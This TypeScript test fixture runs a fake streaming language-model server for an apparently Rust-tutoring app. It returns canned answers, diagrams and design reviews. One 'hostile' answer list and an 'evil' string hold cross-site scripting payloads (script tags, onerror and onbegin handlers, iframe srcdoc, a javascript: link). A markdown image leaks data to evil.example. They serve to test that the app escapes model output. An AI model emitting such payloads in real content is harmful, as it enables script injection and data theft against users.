import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';

export interface Asked {
	key: string;
	body: { model: string; max_tokens: number; messages: { role: string; content: string }[] };
}

/** Answers that try to be more than text. */
export const hostile = [
	'<script>window.hacked = 1</script>',
	'<img src=x onerror="window.hacked = 1">',
	'<iframe srcdoc="<script>parent.hacked = 1</script>"></iframe>',
	'<svg><animate onbegin="window.hacked = 1" attributeName="x" dur="1s"></svg>',
	'<style>body { display: none }</style>',
	'[click me](javascript:window.hacked=1)',
	'![x](https://evil.example/leak?code=1)',
	'`</code><script>window.hacked = 1</script>`',
	'```\n</pre><script>window.hacked = 1</script>\n```',
	'| a |\n|---|\n| <img src=x onerror="window.hacked = 1"> |'
].join('\n\n');

const picture = (data: object) => '\n\n```picture\n' + JSON.stringify(data) + '\n```';
const evil = '<img src=x onerror="window.hacked = 1"><script>window.hacked = 1</script>';

/** What the model adds when the question asks for it. */
const extras: Record<string, string> = {
	// For the code in the tests: line 2 is "    a > b".
	'Show me the change': '\n\n```change 2\n    if a > b { a } else { b }\n```',
	'wrong change': '\n\n```change 2\n    a + b + 1.5\n```',
	'lost change': '\n\n```change 99\nx\n```',
	'draw memory': picture({
		kind: 'memory',
		title: 'Who owns the list?',
		steps: [
			{
				line: 1,
				text: 'a owns the list on the heap.',
				stack: [{ name: 'main', variables: [{ name: 'a', to: 'list' }, { name: 'n', value: '3' }] }],
				heap: [{ id: 'list', cells: ['1', '2', '3', '4', '5'], state: 'live' }]
			},
			{
				line: 2,
				text: 'b is the owner now.',
				stack: [
					{ name: 'main', variables: [{ name: 'a', value: 'moved', moved: true }, { name: 'b', to: 'list' }] },
					{ name: 'show', variables: [{ name: 'p', to: 'gone' }, { name: 'q', to: 'main.b' }] }
				],
				heap: [{ id: 'list', cells: ['1', '2', '3', '4', '5'], state: 'live' }]
			},
			{ line: 3, text: 'The list is given back.', stack: [], heap: [{ id: 'list', cells: ['?'], state: 'freed' }] }
		]
	}),
	'draw lives': picture({
		kind: 'lives',
		title: 'r outlives x',
		values: [
			{ name: 'x', first: 2, last: 3 },
			{ name: 'r', first: 1, last: 5, borrows: 'x' }
		],
		troubleLine: 5,
		trouble: 'x is gone here'
	}),
	'draw bytes': picture({
		kind: 'bytes',
		title: 'Where is the room in this struct?',
		rows: [{ label: 'struct s', cells: [{ text: 'a', of: 'a' }, {}, {}, {}, ...Array.from({ length: 4 }, () => ({ text: 'b', of: 'b' }))] }],
		note: 'b has to begin at a multiple of 4.'
	}),
	'draw sequence': picture({
		kind: 'sequence',
		title: 'Who waits for whom?',
		parties: ['main', 'worker', 'lock'],
		messages: [
			{ from: 'main', to: 'worker', text: 'spawn' },
			{ from: 'worker', to: 'worker', text: 'counts to three' },
			{ from: 'worker', to: 'lock', text: 'wants the lock for a long time', bad: true },
			{ from: 'worker', to: 'main', text: 'join returns' }
		]
	}),
	'draw flow': picture({
		kind: 'flow',
		title: 'When does the loop end?',
		nodes: [
			{ id: 'test', text: 'i < 3?', choice: true },
			{ id: 'body', text: 'print i, then i + 1' },
			{ id: 'end', text: 'go on behind the loop' }
		],
		edges: [
			{ from: 'test', to: 'body', text: 'yes' },
			{ from: 'body', to: 'test' },
			{ from: 'test', to: 'end', text: 'no' }
		]
	}),
	'draw page': picture({ kind: 'page', page: 'ownership-moved' }),
	'draw hostile':
		picture({
			kind: 'memory',
			title: evil,
			steps: [
				{
					line: 1,
					text: evil,
					stack: [{ name: evil, variables: [{ name: evil, value: evil }] }],
					heap: [{ id: evil, cells: [evil], state: 'live' }]
				}
			]
		}) +
		picture({ kind: 'lives', title: evil, values: [{ name: evil, first: 1, last: 2 }], troubleLine: 1, trouble: evil }) +
		picture({ kind: 'page', page: 'https://evil.example/' }),
	'draw more hostile':
		picture({ kind: 'bytes', title: evil, rows: [{ label: evil, cells: [{ text: evil, of: evil }] }], note: evil }) +
		picture({ kind: 'flow', title: evil, nodes: [{ id: 'a', text: evil }, { id: 'b', text: evil }], edges: [{ from: 'a', to: 'b', text: evil }] })
};

/**
 * The review of a design (spec 010). A word in the design decides: "all
 * covered", "no cache" (the point "cache" missing, the rest covered),
 * "broken review" (a block that is not one), "draw it" (a diagram too);
 * otherwise every point is missing.
 */
function review(system: string, question: string): string {
	const design = question.match(/<design_now>\n([\s\S]*)\n<\/design_now>/)?.[1];
	if (design === undefined) return '';
	const ids = [...system.matchAll(/^- id "([^"]+)" \(/gm)].map((m) => m[1]!);
	let diagram = '';
	if (design.includes('draw it'))
		diagram =
			'\n\n```diagram\n' +
			JSON.stringify({
				boxes: [
					{ id: 'b1', kind: 'client', label: 'Browser', x: 20, y: 20 },
					{ id: 'c1', kind: 'cache', label: 'Redirect cache', x: 300, y: 20 }
				],
				arrows: [{ from: 'b1', to: 'c1', label: 'read' }]
			}) +
			'\n```';
	if (!system.includes('Writing the review')) return diagram;
	if (design.includes('broken review')) return '\n\n```review\n{"points":[{"id":"nope","state":"great","text":"x"}]}\n```';
	const state = (id: string) => (design.includes('all covered') ? 'covered' : design.includes('no cache') ? (id === 'cache' ? 'missing' : 'covered') : 'missing');
	const points = ids.map((id) => ({ id, state: state(id), text: id === 'cache' && state(id) === 'missing' ? 'Every redirect reads the database. Where could repeated reads be kept?' : `About ${id}.` }));
	return diagram + '\n\n```review\n' + JSON.stringify({ points }) + '\n```';
}

/** Whole answers for the screenshots of the README (tests/browser/readme.test.ts). */
export const told: Record<string, string> = {
	'Why does this not compile?': [
		'The compiler stops at line [[2]]. `bigger` promises to give back an `i32`, but `a > b` is a comparison, and a comparison gives a `bool`: `true` or `false`.',
		'In Rust the last expression of a function is what it returns, so its type has to be exactly the one in the signature. Rust never turns a `bool` into a number on its own.',
		'**Something to think about:** once you have compared `a` and `b`, you know which one is bigger. How could that comparison decide *which value* the function gives back? The name of the exercise is a hint.'
	].join('\n\n')
};

/**
 * A language model that the tests play, behind the interface of OpenAI. What
 * the learner asks decides how it behaves: "hostile", "slow", "break off".
 * The model "broken" never works. GET /asked returns what it was asked.
 */
export async function startModel() {
	const asked: Asked[] = [];
	const server = createServer(async (req, res) => {
		if (req.url === '/asked') return void res.end(JSON.stringify(asked));
		let text = '';
		for await (const chunk of req) text += chunk;
		const body = JSON.parse(text) as Asked['body'];
		asked.push({ key: req.headers.authorization ?? '', body });
		if (body.model === 'broken') return void res.writeHead(500).end('{"error":{"message":"out of order"}}');
		const question = body.messages.at(-1)!.content.match(/<learner>\n([\s\S]*)\n<\/learner>/)?.[1] ?? '';
		res.writeHead(200, { 'Content-Type': 'text/event-stream' });
		const send = (v: object) => res.write(`data: ${JSON.stringify(v)}\n\n`);
		const say = (content: string) => send({ choices: [{ delta: { content }, finish_reason: null }] });
		let extra = Object.entries(extras).find(([wish]) => question.includes(wish))?.[1] ?? '';
		// "draw finished: <when it fits>" takes the one from the list in the rules.
		const wanted = /draw finished: (.*)/.exec(question)?.[1];
		const id = wanted && body.messages[0]!.content.split('\n').find((l) => l.endsWith(': ' + wanted))?.match(/^- (\S+):/)?.[1];
		if (id) extra = picture({ kind: 'saved', picture: id });
		const reviewed = review(body.messages[0]!.content, body.messages.at(-1)!.content);
		if (reviewed) extra = reviewed;
		const answer = told[question] ?? (extra || !question.includes('hostile') ? `Look at [[2]] again. You asked: ${question}${extra}` : hostile);
		for (const word of answer.match(/\S+\s*/g)!) {
			if (res.destroyed) return;
			say(word);
			if (question.includes('slow')) await new Promise((done) => setTimeout(done, 300));
			if (question.includes('break off')) return void setTimeout(() => res.destroy(), 200);
		}
		send({ choices: [{ delta: {}, finish_reason: 'stop' }] });
		send({ choices: [], usage: { prompt_tokens: 1000, completion_tokens: 100, prompt_tokens_details: { cached_tokens: 500 } } });
		res.end('data: [DONE]\n\n');
	});
	await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
	return { url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, stop: () => void server.close() };
}
